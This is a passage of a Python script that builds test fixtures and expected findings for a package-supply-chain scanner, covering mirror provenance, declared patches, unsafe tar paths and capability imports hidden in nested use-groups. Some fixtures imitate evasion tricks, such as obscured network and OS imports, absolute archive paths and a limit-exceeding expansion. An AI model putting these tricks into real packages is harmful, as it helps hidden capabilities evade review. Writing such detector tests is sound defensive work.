                  "fixtures": [write("fx_mirror_nofile", "1.0.0",
                                     tar_bytes("fx_mirror_nofile-1.0.0", base("fx_mirror_nofile", "1.0.0")))],
                  "expect": ["fx_mirror_nofile@1.0.0 claim-mirror-patch-missing"], "ci": True})

    # 8e+. An object mirror_pin says which versions are mirrors. The one it
    #      leaves out is the author's own release: a file called MIRROR.patch
    #      there claims nothing, and a difference from its tag is a
    #      provenance finding, not a mirror that hides a change.
    def carries(version):
        f = base("fx_mirror_moved", version)
        f["MIRROR.patch"] = PATCH
        return write("fx_mirror_moved", version, tar_bytes("fx_mirror_moved-" + version, f))

    for version in ("1.0.0", "1.1.0"):
        with open(os.path.join(out, "upstream", "fx_mirror_moved@%s.tar" % version), "wb") as fh:
            fh.write(tar_bytes("upstream", base("fx_mirror_moved", version)))
        with open(os.path.join(out, "upstream", "fx_mirror_moved@%s.prefix" % version), "w") as fh:
            fh.write("upstream\n")
    catalog["modules"]["fx_mirror_moved"] = {"mirror": True, "mirror_pin": {"1.0.0": "6" * 40}}
    cases.append({"name": "mirror_pin applies per version", "upstream": True,
                  "fixtures": [carries("1.0.0"), carries("1.1.0")],
                  "expect": ["fx_mirror_moved@1.0.0 claim-mirror-patch-undeclared:MIRROR.patch",
                             "fx_mirror_moved@1.0.0 claim-mirror-differs-undeclared",
                             "fx_mirror_moved@1.1.0 provenance-extra:MIRROR.patch"],
                  "absent": ["fx_mirror_moved@1.1.0 claim-mirror-patch-undeclared:MIRROR.patch",
                             "fx_mirror_moved@1.1.0 claim-mirror-differs-undeclared"], "ci": True})

    # 8e'. mirror_patch is per version: 1.0.0 declares its patch and ships
    #      MIRROR.patch, 1.0.1 carries one too but declares nothing, and
    #      1.0.2 declares a patch but ships none. Only the last two fail.
    v1 = base("fx_mirror_versions", "1.0.0")
    v1["MIRROR.patch"] = PATCH
    v2 = base("fx_mirror_versions", "1.0.1")
    v2["MIRROR.patch"] = PATCH
    v3 = base("fx_mirror_versions", "1.0.2")
    catalog["modules"]["fx_mirror_versions"] = {"mirror": True, "mirror_pin": "5" * 40, "mirror_patch": {
        "1.0.0": "The doc comment in src/lib.rt is reworded.", "1.0.2": "The same rewording, again."}}
    cases.append({"name": "mirror_patch applies per version",
                  "fixtures": [write("fx_mirror_versions", "1.0.0", tar_bytes("fx_mirror_versions-1.0.0", v1)),
                               write("fx_mirror_versions", "1.0.1", tar_bytes("fx_mirror_versions-1.0.1", v2)),
                               write("fx_mirror_versions", "1.0.2", tar_bytes("fx_mirror_versions-1.0.2", v3))],
                  "expect": ["fx_mirror_versions@1.0.1 claim-mirror-patch-undeclared:MIRROR.patch",
                             "fx_mirror_versions@1.0.2 claim-mirror-patch-missing"],
                  "absent": ["fx_mirror_versions@1.0.0 claim-mirror-patch-undeclared:MIRROR.patch",
                             "fx_mirror_versions@1.0.0 claim-mirror-patch-missing",
                             "fx_mirror_versions@1.0.1 claim-mirror-patch-missing",
                             "fx_mirror_versions@1.0.2 claim-mirror-patch-undeclared:MIRROR.patch"], "ci": True})

    # 8e''. Without a strip_prefix nothing is under the prefix, so /MIRROR.patch
    #       is not the patch the catalogue declares.
    catalog["modules"]["fx_noprefix"] = {"mirror": True, "mirror_pin": "6" * 40,
                                         "mirror_patch": {"1.0.0": "The doc comment in src/lib.rt is reworded."}}
    f = base("fx_noprefix", "1.0.0")
    f["MIRROR.patch"] = PATCH
    cases.append({"name": "absolute names without a strip_prefix",
                  "fixtures": [write("fx_noprefix", "1.0.0", tar_bytes("", f), "")],
                  "expect": ["claim-mirror-patch-missing", "tar-outside-prefix:/MIRROR.patch", "tar-unsafe-path:/src/lib.rt"], "ci": True})

    # 8f. Mirrors that say what they are pass: a declared patch whose
    #     provenance differences are acknowledged, and an unmodified mirror
    #     identical to its pin. A blank mirror_patch entry counts as none.
    pinned = base("fx_mirror_patched", "1.0.0")
    shipped = dict(pinned)
    shipped["src/lib.rt"] = CLEAN_LIB.replace("harmless library", "harmless library, repacked")
    shipped["MIRROR.patch"] = PATCH
    for m, tree in (("fx_mirror_patched", pinned), ("fx_mirror_same", base("fx_mirror_same", "1.0.0"))):
        with open(os.path.join(out, "upstream", m + "@1.0.0.tar"), "wb") as fh:
            fh.write(tar_bytes("upstream", tree))
        with open(os.path.join(out, "upstream", m + "@1.0.0.prefix"), "w") as fh:
            fh.write("upstream\n")
    catalog["modules"]["fx_mirror_patched"] = {"mirror": True, "mirror_pin": "3" * 40,
                                               "mirror_patch": {"1.0.0": "The doc comment in src/lib.rt is reworded."}}
    catalog["modules"]["fx_mirror_same"] = {"mirror": True, "mirror_pin": "4" * 40, "mirror_patch": {"1.0.0": " "}}
    cases.append({"name": "mirrors that say what they are pass", "upstream": True, "pass": True,
                  "fixtures": [write("fx_mirror_patched", "1.0.0", tar_bytes("fx_mirror_patched-1.0.0", shipped)),
                               write("fx_mirror_same", "1.0.0", tar_bytes("fx_mirror_same-1.0.0", base("fx_mirror_same", "1.0.0")))],
                  "expect_allowed": ["fx_mirror_patched@1.0.0 provenance-differs:src/lib.rt",
                                     "fx_mirror_patched@1.0.0 provenance-extra:MIRROR.patch"],
                  "absent": ["claim-mirror-patch-missing", "claim-mirror-differs-undeclared",
                             "claim-mirror-patch-undeclared:MIRROR.patch"], "ci": True})

    # 8g. Capability imports hidden inside nested use-groups. A capability
    #     path need not appear as one run of text: `std::os::{fd::AsRawFd,
    #     linux}` names `std::os::fd` and `std::os::linux` without either
    #     string occurring. The first line is verbatim from a published module.
    fang = base("fx_group_fang", "1.0.0", CLEAN_LIB + "\nuse std::os::{fd::AsRawFd, linux};\n")
    deep = base("fx_group_deep", "1.0.0", CLEAN_LIB + (
        "\nuse std::{\n    // the socket\n    os::{ unix::{ net::{UnixStream, /* listener */ UnixListener,}, },\n"
        "        unix::{process::CommandExt} },\n    vec::Vec,\n};\n"))
    selfs = base("fx_group_self", "1.0.0", CLEAN_LIB + "\nuse std::{fs::{self}, env::{self as e,}, string::String};\n")
    cases.append({"name": "capabilities imported through nested use-groups",
                  "fixtures": [write("fx_group_fang", "1.0.0", tar_bytes("fx_group_fang-1.0.0", fang)),
                               write("fx_group_deep", "1.0.0", tar_bytes("fx_group_deep-1.0.0", deep)),
                               write("fx_group_self", "1.0.0", tar_bytes("fx_group_self-1.0.0", selfs))],
                  "expect": ["fx_group_fang@1.0.0 cap-os", "fx_group_fang@1.0.0 cap-fs",
                             "fx_group_deep@1.0.0 cap-net", "fx_group_deep@1.0.0 cap-os",
                             "fx_group_self@1.0.0 cap-fs", "fx_group_self@1.0.0 cap-env"],
                  "absent": ["fx_group_fang@1.0.0 cap-net", "fx_group_deep@1.0.0 cap-fs",
                             "fx_group_self@1.0.0 cap-os"], "ci": True})

    # 8g'. An odd item earlier in a group must not hide a plain one after it:
    #      a raw identifier, a macro variable, and a raw identifier in the
    #      capability path itself.
    raw = base("fx_group_raw", "1.0.0", CLEAN_LIB + "\nuse std::{r#vec::Vec, fs::File};\n")
    mac = base("fx_group_macro", "1.0.0", CLEAN_LIB + (
        "\nmacro_rules! bring {\n    ($a:ident) => {\n        use std::{$a, net::TcpStream};\n    };\n}\n"))
    rawpath = base("fx_group_rawpath", "1.0.0", CLEAN_LIB + "\nuse std::os::r#linux;\n")
    cases.append({"name": "odd items in a use-group hide nothing",
                  "fixtures": [write("fx_group_raw", "1.0.0", tar_bytes("fx_group_raw-1.0.0", raw)),
                               write("fx_group_macro", "1.0.0", tar_bytes("fx_group_macro-1.0.0", mac)),
                               write("fx_group_rawpath", "1.0.0", tar_bytes("fx_group_rawpath-1.0.0", rawpath))],
                  "expect": ["fx_group_raw@1.0.0 cap-fs", "fx_group_macro@1.0.0 cap-net",
                             "fx_group_rawpath@1.0.0 cap-os"],
                  "absent": ["fx_group_raw@1.0.0 cap-net", "fx_group_macro@1.0.0 cap-fs"], "ci": True})

    # 8g''. One long prefix over many short items: written out in full, the
    #       paths would be far larger than the file, so the expansion stops at
    #       its limit and the file is reported instead.
    prefix = "".join("    seg%d::\n" % k for k in range(300))
    items = "".join("    i%d,\n" % k for k in range(1500))
    bomb = base("fx_group_large", "1.0.0", CLEAN_LIB + "\nuse std::\n" + prefix + "{\n" + items + "};\n")
    cases.append({"name": "a use-group that expands past the limit",
                  "fixtures": [write("fx_group_large", "1.0.0", tar_bytes("fx_group_large-1.0.0", bomb))],
                  "expect": ["fx_group_large@1.0.0 use-groups-large:src/lib.rt"],
                  "absent": ["minified:src/lib.rt", "blob:src/lib.rt", "file-large:src/lib.rt"], "ci": True})

    # 8h. The same shapes over pure paths, with IO names only in comments, a
    #     struct literal on a std path and a trailing comma: nothing to report.
    pure = base("fx_group_pure", "1.0.0", CLEAN_LIB + (
        "\nuse std::{\n    collections::{BTreeMap, btree_map::{self, Entry as E},},\n"
        "    // fs::File, net::TcpStream\n    string::{String as S, /* os::linux */ ToString},\n"
        "    vec::*,\n};\n\npub fn r() -> std::ops::Range<u8> { std::ops::Range { start: 0, end: 1 } }\n"))
    cases.append({"name": "pure nested use-groups pass", "pass": True,
                  "fixtures": [write("fx_group_pure", "1.0.0", tar_bytes("fx_group_pure-1.0.0", pure))],
                  "absent": ["cap-fs", "cap-net", "cap-os", "cap-env", "cap-process", "cap-io", "cap-unsafe"],
                  "ci": True})

    # 9. Clean modules pass; an allowlisted finding is reported but passes.
    allowed = base("fx_allowed", "1.0.0", CLEAN_LIB + "\nuse std::net::TcpStream;\n")
    cases.append({"name": "clean and allowlisted modules pass", "pass": True,
                  "fixtures": [write("fx_clean", "1.0.0", tar_bytes("fx_clean-1.0.0", base("fx_clean", "1.0.0"))),
                               write("fx_allowed", "1.0.0", tar_bytes("fx_allowed-1.0.0", allowed))],
                  "expect_allowed": ["fx_allowed@1.0.0 cap-net"], "ci": True})

    with open(os.path.join(out, "catalog.json"), "w") as fh:
        json.dump(catalog, fh, indent=2)
    with open(os.path.join(out, "allowlist.json"), "w") as fh:
        json.dump({"bcr_modules": [], "entries": [
            {"module": m, "version": v, "finding": x, "reason": "Fixture: the three files of the first version."} for m, v, x in sets] + [
            {"module": "fx_escape", "version": "1.0.0", "finding": "tar-link:a?b",
             "reason": "Fixture for the literal question mark only."},
            {"module": "fx_escape", "version": "1.0.0", "finding": "tar-link:a%0Ab",
             "reason": "Fixture for the literal percent sign only."},
            {"module": "fx_allowed", "version": "1.0.0", "finding": "cap-net",
             "reason": "fixture: an acknowledged capability is reported and passes"},
            {"module": "fx_mirror_patched", "version": "1.0.0", "finding": "provenance-differs:src/lib.rt",
             "reason": "fixture: the declared mirror overlay, as MIRROR.patch records it"},
            {"module": "fx_mirror_patched", "version": "1.0.0", "finding": "provenance-extra:MIRROR.patch",
             "reason": "fixture: the overlay itself, shipped as the catalogue says"},
            {"module": "fx_plain", "version": "gnu", "finding": "tar-link:" + long_name[len(p) + 1:] + ".link",
             "reason": "fixture: a link with a long name and a long target, inside the module"},
            {"module": "fx_plain", "version": "limits", "finding": "tar-link:z", "reason": "Fixture: a long link target."},
            {"module": "fx_plain", "version": "limits", "finding": "tar-outside-prefix:BZh9-1AY&SY",
             "reason": "Fixture: a name that starts like bzip2's mark."},
            {"module": "fx_plain", "version": "gnu", "finding": "tar-reader-disagree",
             "reason": "fixture: rattle_tar doesn't know GNU tar's record of a long link target"}]}, fh, indent=2)
    with open(os.path.join(out, "cases.json"), "w") as fh:
        json.dump(cases, fh, indent=2)
    print("wrote %d cases to %s" % (len(cases), out))


if __name__ == "__main__":
    if len(sys.argv) != 2:
        print(__doc__)
        sys.exit(2)
    main(sys.argv[1])
